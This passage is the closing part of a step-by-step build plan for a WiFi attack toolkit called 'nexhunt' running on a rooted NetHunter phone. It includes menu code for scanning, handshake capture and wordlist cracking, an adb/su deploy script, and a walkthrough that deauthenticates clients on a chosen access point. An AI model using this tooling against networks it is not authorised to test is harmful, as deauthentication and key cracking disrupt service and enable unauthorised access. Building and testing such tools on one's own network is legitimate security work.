        sel = input("capture #> ").strip()
        try:
            pcap = os.path.join(HANDSHAKE_DIR, pcaps[int(sel) - 1])
        except (ValueError, IndexError):
            print("[!] invalid")
            return
        wl = input("wordlist path> ").strip()
        key = crack(pcap, wl)
        print("[+] KEY: %s" % key if key else "[!] not found")


def main():
    problems = preflight()
    if problems:
        print("Preflight failed:")
        for p in problems:
            print("  - %s" % p)
        sys.exit(1)
    banner()
    atexit.register(on_exit)
    s = Session()
    _menu("main", [
        ("Scan for networks", s.do_scan),
        ("Targets", s.do_targets),
        ("Crack a handshake", s.do_crack),
    ])


def selftest():
    """--selftest: quick on-device checks. Restores wifi at the end."""
    print("preflight:", preflight() or "OK")
    monitor_on(); print("monitor:", monitor_state()); monitor_off()
    print("[*] restoring wifi"); restore_wifi()


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--selftest":
        selftest()
    else:
        try:
            main()
        except KeyboardInterrupt:
            pass  # atexit handles restore
```

- [ ] **Step 2: Verify import still clean off-device**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: PASS — 15 tests OK (importing the module with all new code must not error or touch hardware).

- [ ] **Step 3: On-device selftest**

Deploy, then:

```bash
adb -s 039f0baf437dda8f shell "su -c 'chroot /data/local/nhsystem/kali-armhf /bin/bash -c \"export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; python3 /usr/local/bin/nexhunt --selftest\"'"
```

Expected: `preflight: OK`, `monitor: 2`, then `[+] wifi restored`.

- [ ] **Step 4: Checkpoint**

Off-device suite green; selftest passes on device.

---

## Task 11: deploy script + backup + README + interactive verification

**Files:**
- Create: `nexhunt/deploy.sh`
- Modify: `/sdcard/nethunter/README.md` on device (append usage)

- [ ] **Step 1: Write deploy script**

Create `nexhunt/deploy.sh`:

```bash
#!/bin/bash
# Deploy nexhunt to the chroot + /sdcard backup, verify md5.
set -e
S=039f0baf437dda8f
K=/data/local/nhsystem/kali-armhf
SRC="$(dirname "$0")/nexhunt.py"
adb -s $S exec-in "su -c 'cat > $K/usr/local/bin/nexhunt; chmod 755 $K/usr/local/bin/nexhunt'" < "$SRC"
adb -s $S exec-in "su -c 'mkdir -p /data/media/0/nethunter; cat > /data/media/0/nethunter/nexhunt.py; chmod 644 /data/media/0/nethunter/nexhunt.py'" < "$SRC"
echo "local:  $(md5 -q "$SRC")"
adb -s $S shell "su -c 'echo -n chroot:; md5sum $K/usr/local/bin/nexhunt | cut -d\" \" -f1; echo -n backup:; md5sum /data/media/0/nethunter/nexhunt.py | cut -d\" \" -f1'"
```

- [ ] **Step 2: Run deploy and confirm md5 match**

Run: `bash /Users/cypher/Documents/GitHub/sandbox/nexhunt/deploy.sh`
Expected: `local`, `chroot`, and `backup` md5s all identical.

- [ ] **Step 3: Append usage to on-device README**

```bash
adb -s 039f0baf437dda8f shell "su -c 'cat >> /data/media/0/nethunter/README.md' <<\"EOF\"

## nexhunt (Nexmon-native toolkit)
Run in NetHunter terminal:  python3 /usr/local/bin/nexhunt
  1) Scan  2) Targets (pick #, then Capture handshake / Deauth / Show clients)
  3) Crack a handshake (pick pcap + wordlist)
Captures saved to /root/handshakes/. Quitting restores wifi automatically.
Restore helper (if wifi/storage misbehaves): setprop ctl.restart vold
EOF"
```

Expected: no error; `tail /sdcard/nethunter/README.md` shows the new section.

- [ ] **Step 4: Full interactive verification (operator-driven)**

In the NetHunter terminal on the phone:

```bash
python3 /usr/local/bin/nexhunt
```

Walk: Scan → Targets → pick your own AP → Show clients → Deauth (confirm) → Capture handshake → Back → Quit. Confirm wifi reconnects on quit.
Expected: menu flows work; deauth reports frames sent; quit restores wifi.

- [ ] **Step 5: Checkpoint**

Off-device suite green; deployed, md5-verified, README updated, interactive flow confirmed.

---

## Self-review notes

- **Spec coverage:** scan (T3,T7,T10), handshake capture (T4,T8), deauth/injection (T2,T6), crack (T9), TUI menu (T10), radio rules + restore (T5), safety/preflight/FUSE (T10), off-device unit tests (T1-4), on-device smoke/selftest (T5-10), deploy+backup+README (T11). All spec sections mapped.
- **Type consistency:** AP records carry `{bssid, ssid, channel, signal, enc}` everywhere (parse_aps → scan → ui → capture_handshake). `deauth(bssid, client, count, iface)` and `build_deauth(bssid, client, reason)` signatures consistent across tasks. `clients` is always `{bssid: set(mac)}`.
- **No placeholders:** every code step contains full code; the only operator-supplied value is the wordlist passphrase in the Task 9 crack smoke test (unavoidable — it's the operator's own secret) and is clearly marked.
